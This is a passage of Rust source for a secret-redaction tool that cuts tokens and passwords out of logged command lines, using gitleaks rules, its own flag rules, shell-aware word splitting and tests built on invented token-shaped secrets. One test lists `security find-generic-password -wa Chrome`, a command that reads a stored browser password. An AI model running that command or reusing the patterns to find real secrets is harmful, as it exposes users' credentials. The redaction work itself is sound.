                            .map_err(|e| format!("{what} has stopwords that do not build: {e}"))?,
                    ),
                },
                other: !v["paths"].is_null() || !v["commits"].is_null(),
            })
        };
        let global = vec![allow(&g["global"], "the global allowlist")?];
        let mut rules = Vec::new();
        let mut file_bound = 0;
        for r in g["rules"].as_array().ok_or("gitleaks.json has no rules")? {
            let id = r["id"].as_str().ok_or("a rule without an id")?;
            keys(r, RULE_KEYS, id)?;
            // Bound to a file's path: never a command line.
            if !r["path"].is_null() {
                file_bound += 1;
                continue;
            }
            let rx = r["regex"].as_str().ok_or(format!("{id} has no regex"))?;
            let allows = match &r["allowlists"] {
                Value::Null => Vec::new(),
                Value::Array(a) => a.iter().map(|v| allow(v, id)).collect::<Result<_, _>>()?,
                _ => return Err(format!("{id} has allowlists that are not a list")),
            };
            let entropy = match &r["entropy"] {
                Value::Null => 0.0,
                v => v
                    .as_f64()
                    .ok_or(format!("{id} has an entropy that is not a number"))?,
            };
            let group = match &r["secretGroup"] {
                Value::Null => 0,
                v => v
                    .as_u64()
                    .ok_or(format!("{id} has a secretGroup that is not a number"))?
                    as usize,
            };
            rules.push(Rule {
                kind: format!("gitleaks:{id}"),
                pattern: rx.to_string(),
                re: OnceLock::new(),
                keywords: strings(&r["keywords"], id)?
                    .into_iter()
                    .map(&mut keyword)
                    .collect(),
                entropy,
                group,
                allows,
                gitleaks: true,
                value_follows: false,
            });
        }
        let evaluated = rules.len();
        let c: Value =
            serde_json::from_str(command_line).map_err(|e| format!("command-line.json: {e}"))?;
        keys(&c, &["about", "flag_words", "rules"], "command-line.json")?;
        let mut words = Vec::new();
        for list in c["flag_words"]
            .as_array()
            .ok_or("command-line.json has no flag_words")?
        {
            keys(list, &["source", "words"], "a list of flag words")?;
            for w in strings(&list["words"], "flag words")? {
                words.push(Word(plain_name(&w)));
            }
        }
        for r in c["rules"]
            .as_array()
            .ok_or("command-line.json has no rules")?
        {
            let kind = r["kind"].as_str().ok_or("a rule without a kind")?;
            keys(r, &["kind", "keywords", "regex", "value_follows"], kind)?;
            let rx = r["regex"].as_str().ok_or(format!("{kind} has no regex"))?;
            let value_follows = match &r["value_follows"] {
                Value::Null => false,
                v => v.as_bool().ok_or(format!(
                    "{kind} has a value_follows that is not true or false"
                ))?,
            };
            rules.push(Rule {
                kind: kind.to_string(),
                pattern: rx.to_string(),
                re: OnceLock::new(),
                keywords: strings(&r["keywords"], kind)?
                    .into_iter()
                    .map(&mut keyword)
                    .collect(),
                entropy: 0.0,
                group: 0,
                allows: Vec::new(),
                gitleaks: false,
                value_follows,
            });
        }
        let gate = AhoCorasick::builder()
            .ascii_case_insensitive(true)
            .build(&keywords)
            .map_err(|e| format!("the keywords: {e}"))?;
        Ok(Set {
            rules,
            global,
            gate,
            words,
            evaluated,
            file_bound,
            allowlists_dropped: dropped,
        })
    }

    /// Planted invented secrets, one of each form, that must be cut with their kind each time
    /// the set loads: a set that loads and cuts nothing is not taken for one that works.
    fn self_test(&self) -> Result<(), String> {
        for (args, kind, secret) in PLANTED {
            let cut = Args(cut_with(
                Some(self),
                args.iter().map(|a| text_pieces(a)).collect(),
            ));
            let shown = cut.shown(str::to_string).concat();
            if shown.contains(secret) || !cut.cuts().iter().any(|c| c.kind == *kind) {
                return Err(format!("the planted secret of {kind} was not cut"));
            }
        }
        Ok(())
    }

    /// Whether this set cuts by `kind`: a pattern's, or one of the core's own.
    fn knows(&self, kind: &str) -> bool {
        [FLAG_VALUE, TOO_LONG, NO_PATTERNS].contains(&kind)
            || self.rules.iter().any(|r| r.kind == kind)
    }

    /// A source's text as pieces, each exemption apart: a well-formed mark of a kind this set
    /// cuts, bare or with its backslash doubled as JSON writes it, and a kind this set cuts as
    /// the core prints it in a list of cuts (`"kind":"<kind>"`), each a piece quoted; the rest
    /// text. A mark of another kind, and a kind in any other place, is text read as any other
    /// text is: its kind could be a secret, and `<kind>=<value>` is a name and its value.
    fn quoted(&self, s: &str) -> Vec<Piece> {
        let mut exempt: Vec<(usize, usize)> = marks(s)
            .into_iter()
            .filter(|(_, _, kind, _)| self.knows(kind))
            .map(|(start, end, ..)| {
                let doubled = s[..start].ends_with('\\');
                (start - usize::from(doubled), end)
            })
            .collect();
        static LISTED: OnceLock<Regex> = OnceLock::new();
        let listed = LISTED
            .get_or_init(|| compile(r#""kind"\s*:\s*"([a-z0-9:._-]+)""#).expect("a fixed pattern"));
        for c in listed.captures_iter(s.as_bytes()) {
            let kind = c.get(1).expect("the group of the kind");
            if self.knows(&s[kind.start()..kind.end()]) {
                exempt.push((kind.start(), kind.end()));
            }
        }
        exempt.sort_unstable();
        let mut out = Vec::new();
        let mut at = 0;
        for (start, end) in exempt {
            if start > at {
                out.push(Piece::Text(s[at..start].to_string()));
            }
            out.push(Piece::Quoted(s[start..end].to_string()));
            at = end;
        }
        if at < s.len() {
            out.push(Piece::Text(s[at..].to_string()));
        }
        out
    }

    /// The spans the patterns take as secrets in `line`, a reading of the line `words` were read
    /// from, with the kind of each, placed in that line by `at`, which gives the place there of
    /// each byte of `line`. A value that follows its key is looked for only in the reading that
    /// keeps the line's places, given `inert`, the exempt spans it holds as blanks: the value then begins at the end of its key,
    /// or at the first exempt span the key's match runs into, and is read on the line itself.
    fn spans(
        &self,
        line: &str,
        words: &Words,
        at: impl Fn(usize) -> usize,
        inert: Option<&[(usize, usize)]>,
    ) -> Option<Vec<(usize, usize, String)>> {
        let place = |s: usize, e: usize| (at(s), at(e));
        let bytes = line.as_bytes();
        let found: BTreeSet<usize> = self
            .gate
            .find_overlapping_iter(bytes)
            .map(|m| m.pattern().as_usize())
            .collect();
        let breaks: Vec<usize> = line
            .bytes()
            .enumerate()
            .filter(|(_, b)| *b == b'\n')
            .map(|(i, _)| i)
            .collect();
        let mut out = Vec::new();
        for r in &self.rules {
            if !r.keywords.is_empty() && !r.keywords.iter().any(|k| found.contains(k)) {
                continue;
            }
            let re = r.regex()?;
            if r.value_follows {
                let Some(inert) = inert else {
                    continue;
                };
                // The value begins where the match ends, in the argument it begins in; its key
                // is the group `key`, or the whole match.
                for c in re.captures_iter(bytes) {
                    let m = c.get(0).expect("a match has its whole");
                    let vs = inert
                        .iter()
                        .map(|e| e.0)
                        .find(|s| (m.start()..m.end()).contains(s))
                        .unwrap_or(m.end());
                    // The arguments cover the line, so every end is in one of them.
                    let arg = words.bounds.partition_point(|b| b.1 < vs);
                    // A key in an earlier argument is before this one's first space too.
                    let key = c.name("key").map_or(m.start(), |k| k.start());
                    let ve = words.value_end(arg, key, vs);
                    if vs < ve {
                        out.push((vs, ve, r.kind.clone()));
                    }
                }
                continue;
            }
            for m in re.find_iter(bytes) {
                // gitleaks trims newlines off a match.
                let raw = &bytes[m.start()..m.end()];
                let lead = raw.iter().take_while(|b| **b == b'\n').count();
                let trail = raw[lead..]
                    .iter()
                    .rev()
                    .take_while(|b| **b == b'\n')
                    .count();
                let (ms, me) = (floor(line, m.start() + lead), ceil(line, m.end() - trail));
                if ms >= me {
                    continue;
                }
                let matched = &line[ms..me];
                // The secret: the rule's secret group, or else its first non-empty group, as
                // the regular expression gives them over the match alone; else the match.
                let (ss, se) = match re.captures(matched.as_bytes()) {
                    Some(c) if c.len() >= 2 => {
                        let g = if r.group > 0 {
                            c.get(r.group)
                        } else {
                            (1..c.len())
                                .filter_map(|i| c.get(i))
                                .find(|g| !g.is_empty())
                        };
                        match g.filter(|g| !g.is_empty()) {
                            Some(g) => (floor(line, ms + g.start()), ceil(line, ms + g.end())),
                            None => (ms, me),
                        }
                    }
                    _ => (ms, me),
                };
                let secret = &line[ss..se];
                if r.entropy != 0.0 && entropy(secret) <= r.entropy {
                    continue;
                }
                let around = line_of(line, &breaks, ms, me);
                let allowed = |a: &Allow| allowed(a, secret, matched, around);
                if (r.gitleaks && self.global.iter().any(allowed)) || r.allows.iter().any(allowed) {
                    continue;
                }
                let (ss, se) = place(ss, se);
                out.push((ss, se, r.kind.clone()));
            }
        }
        Some(out)
    }

    /// Values of names a word names: a name at each `=` or `:` of a word, taken from the word's
    /// start or from the `=`, `:`, `&` or `?` before it (`--name=value`, `name:value`,
    /// `--set=db.password=value`, `user=a&password=value`), and a flag `--name` whose value is
    /// the next word of its argument or, standing alone, the next argument. Names are read from
    /// the same words the values are, with their quotes taken off (`"--password" value`). A name
    /// holds only letters, digits, `_`, `-` and `.`, so a word inside a path or another word
    /// (`find-generic-password`) is never one. After a flag with no `=` or `:`, a word that
    /// begins with `-` is the next flag, never a value; after `=` or `:` the value is taken
    /// whatever it begins with. Where each value ends is `value_end`'s.
    fn flag_values(&self, words: &Words) -> Vec<(usize, usize, String)> {
        let mut out = Vec::new();
        let named = |name: &str| {
            name.bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-' || b == b'.')
                && {
                    let name = plain_name(name);
                    self.words.iter().any(|w| w.matches(&name))
                }
        };
        // A value is the text after `vs`; `dash` says whether, unquoted, it begins with `-`.
        let mut value = |arg: usize, key: usize, vs: usize, dash: bool| {
            if !dash {
                let ve = words.value_end(arg, key, vs);
                if vs < ve {
                    out.push((vs, ve, FLAG_VALUE.to_string()));
                }
            }
        };
        for (i, list) in words.words.iter().enumerate() {
            for (t, w) in list.iter().enumerate() {
                let text = w.text.as_str();
                let bare = text.trim_start_matches('-');
                let from = text.len() - bare.len();
                let mut name = from;
                for (p, b) in text.bytes().enumerate().skip(from) {
                    match b {
                        b'=' | b':' => {
                            if named(&text[name..p]) {
                                let vs = w.at.get(p).map_or(w.end, |at| at + 1);
                                value(i, w.start, vs, false);
                            }
                            name = p + 1;
                        }
                        b'&' | b'?' => name = p + 1,
                        _ => {}
                    }
                }
                if from > 0 && !bare.contains(['=', ':']) && named(bare) {
                    match list.get(t + 1) {
                        Some(n) => value(i, w.start, n.start, n.text.starts_with('-')),
                        None => {
                            if let Some(n) = words.words.get(i + 1).and_then(|l| l.first()) {
                                value(i + 1, n.start, n.start, n.text.starts_with('-'));
                            }
                        }
                    }
                }
            }
        }
        out
    }
}

/// One word of an argument as a shell reads it: where it begins and ends in the line, its text
/// with the quotes and escapes taken off, and where in the line each byte of that text is.
struct Word2 {
    start: usize,
    end: usize,
    text: String,
    at: Vec<usize>,
}

/// The words of each argument of a line, read once, so that names and values come from the
/// same reading and where a value ends is the one decision `Words::value_end` makes, for every
/// form of the core's own, at the cost of a lookup.
struct Words {
    bounds: Vec<(usize, usize)>,
    /// The words of each argument.
    words: Vec<Vec<Word2>>,
    /// For each byte of the line, where the shell word it is in ends: the end of its argument
    /// from where the reading stopped following the shell.
    end: Vec<usize>,
    /// For each argument, where its first whitespace is, or its end.
    space: Vec<usize>,
}

/// Whether the shell text at `rest` is a construct this reader does not follow exactly, so that
/// no word ends after it in its argument: a backtick, `$(`, `${`, `$[`, `$'` and a process
/// substitution (`<(`, `>(`), whatever quote it stands in. A backslash before a character no
/// shell needs escaped is one too, as is a quote never closed. Rather than follow more of the
/// shell, more is cut. What a shell splits otherwise is followed: a here-string's word is an
/// ordinary word, a here-document's body is input and no value, and a brace expansion keeps its
/// spaces quoted or escaped.
fn unfollowed(rest: &[u8]) -> bool {
    rest.first() == Some(&b'`')
        || [b"$(", b"${", b"$[", b"$'", b"<(", b">("]
            .iter()
            .any(|s| rest.starts_with(*s))
}

impl Words {
    /// Each argument read from its start as a shell reads a word: quotes and backslash escapes
    /// followed. From the first thing it cannot follow (`unfollowed`), no word ends before the
    /// argument does, and the rest is split at whitespace only, so the names in it are still
    /// found and each of their values runs to the end of the argument. A mark, the core's or one
    /// a source quoted, at `marks`, is one piece of a word that adds nothing to its text: a value
    /// already cut, never part of a name.
    fn new(line: &str, bounds: &[(usize, usize)], marks: &[(usize, usize)]) -> Words {
        let b = line.as_bytes();
        let mut end = vec![line.len(); line.len() + 1];
        let mut space = Vec::with_capacity(bounds.len());
        let mut all = Vec::with_capacity(bounds.len());
        for &(a0, a1) in bounds {
            space.push(
                b[a0..a1]
                    .iter()
                    .position(u8::is_ascii_whitespace)
                    .map_or(a1, |p| a0 + p),
            );
            let mut list: Vec<Word2> = Vec::new();
            // The word being read: its start, its text's bytes and where each is.
            let mut cur: Option<(usize, Vec<u8>, Vec<usize>)> = None;
            let mut boundary = vec![false; a1 - a0];
            let mut quote: Option<u8> = None;
            let mut stop = a1;
            let mut i = a0;
            while i < a1 {
                let c = b[i];
                if quote.is_none() && c.is_ascii_whitespace() {
                    boundary[i - a0] = true;
                    if let Some(w) = cur.take() {
                        list.push(word(w, i));
                    }
                    i += 1;
                    continue;
                }
                let w = cur.get_or_insert_with(|| (i, Vec::new(), Vec::new()));
                if let Ok(m) = marks.binary_search_by_key(&i, |m| m.0) {
                    i = marks[m].1;
                    continue;
                }
                if unfollowed(&b[i..a1]) {
                    stop = i;
                    break;
                }
                match (quote, c) {
                    (None | Some(b'"'), b'\\') => match b.get(i + 1).filter(|_| i + 1 < a1) {
                        Some(&n) if n.is_ascii_whitespace() || b"'\"\\$`".contains(&n) => {
                            w.1.push(n);
                            w.2.push(i + 1);
                            i += 1;
                        }
                        _ => {
                            stop = i;
                            break;
                        }
                    },
                    (None, b'\'' | b'"') => quote = Some(c),
                    (Some(q), c) if c == q => quote = None,
                    _ => {
                        w.1.push(c);
                        w.2.push(i);
                    }
                }
                i += 1;
            }
            if stop == a1 && quote.is_some() {
                // A quote never closed is not followed either: the word it is in is read again
                // from its start as what follows is.
                if let Some(w) = cur.take() {
                    stop = w.0;
                }
            }
            // From `stop`, words are split at whitespace only, the one being read continued, and
            // quotes are left out of their text, so a name in quotes is still a name.
            let mut j = stop;
            while j < a1 {
                if b[j].is_ascii_whitespace() {
                    if let Some(w) = cur.take() {
                        list.push(word(w, j));
                    }
                } else {
                    let w = cur.get_or_insert_with(|| (j, Vec::new(), Vec::new()));
                    if let Ok(m) = marks.binary_search_by_key(&j, |m| m.0) {
                        j = marks[m].1;
                        continue;
                    }
                    if !b"'\"".contains(&b[j]) {
                        w.1.push(b[j]);
                        w.2.push(j);
                    }
                }
                j += 1;
            }
            if let Some(w) = cur.take() {
                list.push(word(w, a1));
            }
            let mut next = a1;
            for i in (a0..a1).rev() {
                if boundary[i - a0] {
                    next = i;
                }
                end[i] = next;
            }
            all.push(list);
        }
        Words {
            bounds: bounds.to_vec(),
            words: all,
            end,
            space,
        }
    }

    /// Where a value that begins at `vs` ends, in the argument `arg`, for the key or flag that
    /// begins at `key`, the same whatever the value begins with. When the key starts the
    /// argument, the argument is one word a program was given, and the value is the rest of it,
    /// spaces and all. Inside a longer text, such as a command line given as one argument, the
    /// value is one shell word, to the end of the argument where its quoting cannot be followed.
    /// When unsure, more is cut.
    fn value_end(&self, arg: usize, key: usize, vs: usize) -> usize {
        let a1 = self.bounds[arg].1;
        if key <= self.space[arg] {
            return a1;
        }
        self.end[vs].min(a1)
    }
}

/// The invented secrets of the self-test: the arguments, the kind that must cut them, and the
/// secret.
const PLANTED: &[(&[&str], &str, &str)] = &[
    (
        // Split, so that no scanner takes this source for one that holds a token.
        &[
            "tool",
            concat!("gh", "p_Fk7Qz2Lm9Xw4Rt8Yp3Vn6Bc1Hd5Js0Ga7Ke2"),
        ],
        "gitleaks:github-pat",
        concat!("gh", "p_Fk7Qz2Lm9Xw4Rt8Yp3Vn6Bc1Hd5Js0Ga7Ke2"),
    ),
    (
        &["node", "app.js", "--password", "Fake-Pa55word"],
        FLAG_VALUE,
        "Fake-Pa55word",
    ),
    (
        &[
            "git",
            "clone",
            "https://someone:FakePassw0rd@git.example.invalid/r.git",
        ],
        "detect-secrets:basic-auth",
        "FakePassw0rd",
    ),
    (
        &[
            "curl",
            "-H",
            "Authorization: Bearer FAKEexample0opaque1token2",
            "https://example.invalid",
        ],
        "immunity:authorization",
        "FAKEexample0opaque1token2",
    ),
    (
        &["mysql", "-u", "root", "-pFakePassw0rdExample", "app"],
        "immunity:mysql-password",
        "FakePassw0rdExample",
    ),
];

/// A word read, ending at `end`. Only ASCII quotes and backslashes are left out of its bytes, so
/// they stay UTF-8.
fn word((start, bytes, at): (usize, Vec<u8>, Vec<usize>), end: usize) -> Word2 {
    Word2 {
        start,
        end,
        text: String::from_utf8_lossy(&bytes).into_owned(),
        at,
    }
}

fn allowed(a: &Allow, secret: &str, matched: &str, line: &str) -> bool {
    let target = match a.target {
        Target::Secret => secret,
        Target::Match => matched,
        Target::Line => line,
    };
    let by_regex = a.regexes.iter().any(|r| r.is_match(target.as_bytes()));
    let by_word = a
        .stopwords
        .as_ref()
        .is_some_and(|w| w.is_match(&secret.to_lowercase()));
    if a.and {
        let mut checks = Vec::new();
        if !a.regexes.is_empty() {
            checks.push(by_regex);
        }
        if a.stopwords.is_some() {
            checks.push(by_word);
        }
        if a.other {
            checks.push(false);
        }
        !checks.is_empty() && checks.iter().all(|c| *c)
    } else {
        by_regex || by_word
    }
}

/// gitleaks's `shannonEntropy`: counted per character, over the length in bytes.
fn entropy(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts: std::collections::BTreeMap<char, usize> = Default::default();
    for c in s.chars() {
        *counts.entry(c).or_default() += 1;
    }
    let n = s.len() as f64;
    counts
        .values()
        .map(|&c| {
            let f = c as f64 / n;
            -f * f.log2()
        })
        .sum()
}

/// The line of `text` the span is on, as gitleaks's `line` target reads it, by where its
/// newlines are.
fn line_of<'a>(text: &'a str, breaks: &[usize], s: usize, e: usize) -> &'a str {
    let start = match breaks.partition_point(|b| *b < s) {
        0 => 0,
        i => breaks[i - 1] + 1,
    };
    let end = breaks
        .get(breaks.partition_point(|b| *b < e))
        .copied()
        .unwrap_or(text.len());
    &text[start..end]
}

fn floor(t: &str, mut i: usize) -> usize {
    while !t.is_char_boundary(i) {
        i -= 1;
    }
    i
}

fn ceil(t: &str, mut i: usize) -> usize {
    while !t.is_char_boundary(i) {
        i += 1;
    }
    i
}

#[cfg(test)]
mod tests {
    use super::*;

    /// One text from a source, cut and shown: each piece of text through `esc`.
    fn text(s: &str, esc: impl Fn(&str) -> String) -> String {
        Text::source(s).shown(esc)
    }

    impl Text {
        /// The text shown: each piece of text through `esc`, each mark as it is.
        fn shown(&self, esc: impl Fn(&str) -> String) -> String {
            show(&self.0, &esc)
        }
    }

    // Every secret here is invented. Token-shaped ones are made when the test runs, a prefix and
    // a body in the shape gitleaks's own generator gives (`utils.GenerateSampleSecret`), so no
    // literal in the source looks like a real token.

    fn strings(args: &[&str]) -> Vec<String> {
        args.iter().map(|a| a.to_string()).collect()
    }

    /// `n` characters of `charset`, the same for the same seed.
    fn body(charset: &str, n: usize, seed: u64) -> String {
        let chars: Vec<char> = charset.chars().collect();
        let mut x = seed
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        (0..n)
            .map(|_| {
                x = x
                    .wrapping_mul(6364136223846793005)
                    .wrapping_add(1442695040888963407);
                chars[((x >> 33) as usize) % chars.len()]
            })
            .collect()
    }

    const ALNUM: &str = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    const LOWER: &str = "abcdefghijklmnopqrstuvwxyz0123456789";
    const HEX: &str = "0123456789abcdef";

    /// One invented secret in the shape of each of these rules of gitleaks's, and the arguments
    /// that hold it.
    fn samples() -> Vec<(&'static str, Vec<String>, String)> {
        let token = |prefix: &[&str], charset: &str, n: usize, seed: u64| {
            format!("{}{}", prefix.concat(), body(charset, n, seed))
        };
        let alone = |t: String| (vec!["tool".to_string(), t.clone()], t);
        let mut out = vec![
            ("github-pat", alone(token(&["gh", "p_"], ALNUM, 36, 1))),
            ("gitlab-pat", alone(token(&["gl", "pat-"], ALNUM, 20, 2))),
            (
                "aws-access-token",
                alone(token(
                    &["AK", "IA"],
                    "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567",
                    16,
                    3,
                )),
            ),
            (
                "npm-access-token",
                alone(token(&["np", "m_"], LOWER, 36, 4)),
            ),
            (
                "slack-bot-token",
                alone(format!(
                    "{}{}-{}-{}",
                    ["xo", "xb-"].concat(),
                    body("0123456789", 12, 5),
                    body("0123456789", 12, 6),
                    body(ALNUM, 24, 7)
                )),
            ),
            (
                "anthropic-api-key",
                alone(format!(
                    "{}{}AA",
                    ["sk-ant-", "api03-"].concat(),
                    body(ALNUM, 93, 8)
                )),
            ),
            (
                "digitalocean-pat",
                alone(token(&["dop_", "v1_"], HEX, 64, 9)),
            ),
            (
                "vault-service-token",
                alone(token(&["hv", "s."], ALNUM, 95, 10)),
            ),
            (
                "pypi-upload-token",
                alone(token(&["pypi-AgEI", "cHlwaS5vcmc"], ALNUM, 60, 11)),
            ),
            (
                "age-secret-key",
                alone(token(
                    &["AGE-SECRET-", "KEY-1"],
                    "QPZRY9X8GF2TVDW0S3JN54KHCE6MUA7L",
                    58,
                    12,
                )),
            ),
            (
                "sendgrid-api-token",
                alone(token(&["S", "G."], ALNUM, 66, 13)),
            ),
            (
                "huggingface-access-token",
                alone(token(&["h", "f_"], "abcdefghijklmnopqrstuvwxyz", 34, 14)),
            ),
            (
                "jwt",
                alone(format!(
                    "eyJ{}.eyJ{}.{}",
                    body(ALNUM, 20, 15),
                    body(ALNUM, 24, 16),
                    body(ALNUM, 30, 17)
                )),
            ),
        ]
        .into_iter()
        .map(|(id, (args, secret))| (id, args, secret))
        .collect::<Vec<_>>();
        let password = body(ALNUM, 16, 18);
        out.push((
            "curl-auth-user",
            strings(&[
                "curl",
                "-u",
                &format!("someone:{password}"),
                "https://example.invalid",
            ]),
            password,
        ));
        let key = body(ALNUM, 24, 19);
        out.push((
            "generic-api-key",
            strings(&["sh", "-c", &format!("export API_KEY={key} && make")]),
            key,
        ));
        out
    }

    fn kinds(a: &Args) -> Vec<String> {
        a.cuts().into_iter().map(|c| c.kind).collect()
    }

    fn plain(a: &Args) -> Vec<String> {
        a.shown(str::to_string)
    }

    #[test]
    fn every_pattern_of_gitleaks_that_is_not_bound_to_a_file_compiles_and_the_set_loads_whole() {
        // 217 of the 222 rules apply to a command line; 5 are bound to a file's path. RE2 takes
        // 4 allowlist expressions `regex` refuses for a literal brace; without them more is cut,
        // and a set that drops more is noticed here.
        let s = set().unwrap();
        assert_eq!(
            (s.evaluated, s.file_bound, s.allowlists_dropped),
            (217, 5, 4)
        );
        // Each is compiled at its first use, so here each is compiled.
        assert!(s.rules.iter().all(|r| r.regex().is_some()));
    }

    #[test]
    fn a_secret_in_the_shape_of_a_rule_is_cut_with_that_rule_named_and_nothing_of_it_is_shown() {
        for (id, args, secret) in samples() {
            let a = Args::raw(&args);
            let shown = plain(&a).concat();
            assert!(!shown.contains(&secret), "{id}: {shown}");
            assert!(
                kinds(&a).contains(&format!("gitleaks:{id}")),
                "{id}: {:?}",
                a.cuts()
            );
        }
    }

    #[test]
    fn ordinary_command_lines_are_left_as_they_are() {
        // Hashes, ids, flags with secret-sounding names that are not secrets, and the forms the
        // core's own rules must stay silent on.
        for args in [
            &[
                "git",
                "checkout",
                "3f786850e387550fdab836ed7e6dc881de23001b",
            ][..],
            &["git", "commit", "-m", "fix the parser"],
            &["kubectl", "get", "secret", "app-config", "-n", "default"],
            &["security", "find-generic-password", "-wa", "Chrome"],
            &["tool", "--token-count", "42"],
            &["tool", "--max-tokens", "512"],
            &["tool", "--session-name", "deploy"],
            &["tool", "--password", "-v"],
            &["node", "--max-old-space-size=4096", "server.js"],
            &[
                "open",
                // Split, as every token-shaped sample here is.
                concat!(
                    "https://example.invalid/?id=123e4567-",
                    "e89b-12d3-a456-426614174000"
                ),
            ],
            &[
                "git",
                "clone",
                "ssh://git@git.example.invalid:22/org/repo.git",
            ],
            &["git", "clone", "git@git.example.invalid:org/repo.git"],
            &[
                "curl",
                "-H",
                "Accept: application/json",
                "https://example.invalid",
            ],
            &["mysql", "-u", "root", "-p", "app"],
            &["mysql", "-P", "3306", "-h", "db.example.invalid"],
            &["ls", "-pF"],
            &["npm", "install", "--save-dev", "typescript"],
            &[
                "shasum",
                "-a",
                "256",
                "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            ],
        ] {
            let a = Args::raw(&strings(args));
            assert!(a.cuts().is_empty(), "{args:?}: {:?}", a.cuts());
            assert_eq!(plain(&a), args);
        }
    }

    #[test]
    fn the_forms_gitleaks_misses_on_a_command_line_are_cut_by_the_command_line_rules() {
        // Each of the core's own forms, with the secret and the kind that must cut it. The
        // flag, the user name and the scheme stay.
        for (args, kind, secret, kept) in [
            (
                &["node", "app.js", "--password", "Fake pass phrase"][..],
                FLAG_VALUE,
                "Fake pass phrase",
                "--password",
            ),
            (
                &["sysadminctl", "-addUser", "x", "-password", "FakePw1"],
                FLAG_VALUE,
                "FakePw1",
                "-password",
            ),
            (
                &["runner", "config", "--token=FAKE0runner1token"],
                FLAG_VALUE,
                "FAKE0runner1token",
                "--token=",
            ),
            (
                &["openssl", "enc", "-pass", "pass:FakePw2"],
                FLAG_VALUE,
                "FakePw2",
                "-pass",
            ),
            (
                &["sh", "-c", "mysql --password 'Fake pw 3' db"],
                FLAG_VALUE,
                "Fake pw 3",
                "--password",
            ),
            (
                &["env", "DB_PASSWORD=FakePw4", "app"],
                FLAG_VALUE,
                "FakePw4",
                "DB_PASSWORD=",
            ),
            (
                &[
                    "git",
                    "clone",
                    "https://someone:FakePw5@git.example.invalid/r.git",
                ],
                "detect-secrets:basic-auth",
                "FakePw5",
                "https://someone:",
            ),
            (
                &[
                    "curl",
                    "-H",
                    "Authorization: Bearer FAKEopaque6token",
                    "https://example.invalid",
                ],
                "immunity:authorization",
                "FAKEopaque6token",
                "Authorization: Bearer ",
            ),
            (
                &[
                    "curl",
                    "-H",
                    "authorization:FAKEopaque7token",
                    "https://example.invalid",
                ],
                "immunity:authorization",
                "FAKEopaque7token",
                "authorization:",
            ),
            (
                &["/usr/local/bin/mysql", "-u", "root", "-pFakePw8", "app"],
                "immunity:mysql-password",
                "FakePw8",
                "-p",
            ),
            (
                &["sh", "-c", "mariadb-dump -h db -pFakePw9 app > a.sql"],
                "immunity:mysql-password",
                "FakePw9",
                "-p",
            ),
        ] {
            let a = Args::raw(&strings(args));
            let shown = plain(&a).join(" ");
            assert!(!shown.contains(secret), "{args:?}: {shown}");
            assert!(shown.contains(kept), "{args:?}: {shown}");
            assert!(
                kinds(&a).iter().any(|k| k == kind),
                "{args:?}: {:?}",
                a.cuts()
            );
        }
    }

    #[test]
    fn only_the_secret_is_replaced_and_the_program_the_flag_the_key_and_the_delimiter_stay() {
        let pw = body(ALNUM, 16, 20);
        let a = Args::raw(&strings(&[
            "curl",
            "-u",
            &format!("someone:{pw}"),
            "https://example.invalid",
        ]));
        assert_eq!(
            plain(&a),
            [
                "curl",
                "-u",
                "\\cut{gitleaks:curl-auth-user 24}",
                "https://example.invalid"
            ]
        );
        let key = body(ALNUM, 24, 21);
        let a = Args::raw(&strings(&[
            "sh",
            "-c",
            &format!("export API_KEY={key} && make"),
        ]));
        assert_eq!(
            plain(&a),
            [
                "sh",
                "-c",
                "export API_KEY=\\cut{gitleaks:generic-api-key 24} && make"
            ]
        );
    }

    #[test]
    fn a_cut_stays_inside_its_argument_and_the_arguments_keep_their_count() {
        // A private key's block crosses three arguments; each part is cut in its own argument,
        // and the space that joined them is no argument's.
        let args = strings(&[
            "tool",
            "-----BEGIN PRIVATE KEY-----",
            &body(ALNUM, 64, 22),
            "-----END PRIVATE KEY-----",
            "--out",
            "a.pem",
        ]);
        let a = Args::raw(&args);
        assert_eq!(a.0.len(), args.len());
        let shown = plain(&a);
        assert_eq!(
            (&shown[0], &shown[4], &shown[5]),
            (
                &"tool".to_string(),
                &"--out".to_string(),
                &"a.pem".to_string()
            )
        );
        let cut: Vec<usize> = a.cuts().iter().map(|c| c.argument).collect();
        assert_eq!(cut, [1, 2, 3]);
        assert_eq!(
            a.cuts().iter().map(|c| c.length).collect::<Vec<_>>(),
            [27, 64, 25]
        );
    }

    #[test]
    fn the_marks_in_the_text_and_the_list_of_cuts_agree_kind_by_kind() {
        let mut args = Vec::new();
        for (_, a, _) in samples() {
            args.extend(a);
        }
        args.extend(strings(&["--password", "FakePw10"]));
        let a = Args::raw(&args);
        let mut from_marks = Vec::new();
        for (argument, text) in a.store().iter().enumerate() {
            for p in parse(text) {
                if let Piece::Cut { kind, length } = p {
                    from_marks.push(Cut {
                        argument,
                        kind,
                        length,
                    });
                }
            }
        }
        assert_eq!(from_marks, a.cuts());
        assert_eq!(a.cuts().len(), samples().len() + 1);
    }

    #[test]
    fn a_secret_across_the_cap_of_a_report_s_text_shows_no_part_of_it() {
        use crate::status::{TEXT_CAP, said_text};
        let token = github_token();
        let cut = mark("gitleaks:github-pat", token.len());
        let prefix = format!("{}=", "x".repeat(TEXT_CAP - cut.len() - 1));

        let args = Args::raw(&[format!("{prefix}{token}")]);
        let shown = args.shown(crate::escaped::shown).pop().unwrap();
        assert_eq!(crate::status::capped(shown), format!("{prefix}{cut}"));
        assert_eq!(
            said_text(&format!("{prefix}{token}")),
            format!("{prefix}{cut}")
        );
        assert_eq!(
            said_text(&format!("x{prefix}{token}")),
            format!("x{prefix}…")
        );
    }

    #[test]
    fn what_is_kept_reads_back_as_it_was_cut_and_a_source_never_writes_a_mark() {
        // In the store a source's backslash is `\u{5c}`, so a mark spelled out in an argument is
        // text, never a cut, and reads back as the argument it was.
        let token = format!("{}{}", ["gh", "p_"].concat(), body(ALNUM, 36, 24));
        let args = strings(&[
            "echo",
            "\\cut{gitleaks:github-pat 40}",
            "C:\\u{41}\\x",
            &token,
        ]);
        let kept = Args::raw(&args);
        let back = Args::stored(&kept.store());
        assert_eq!(back, kept);
        assert_eq!(kinds(&back), ["gitleaks:github-pat"]);
        assert_eq!(&plain(&back)[..3], &args[..3]);
    }

    #[test]
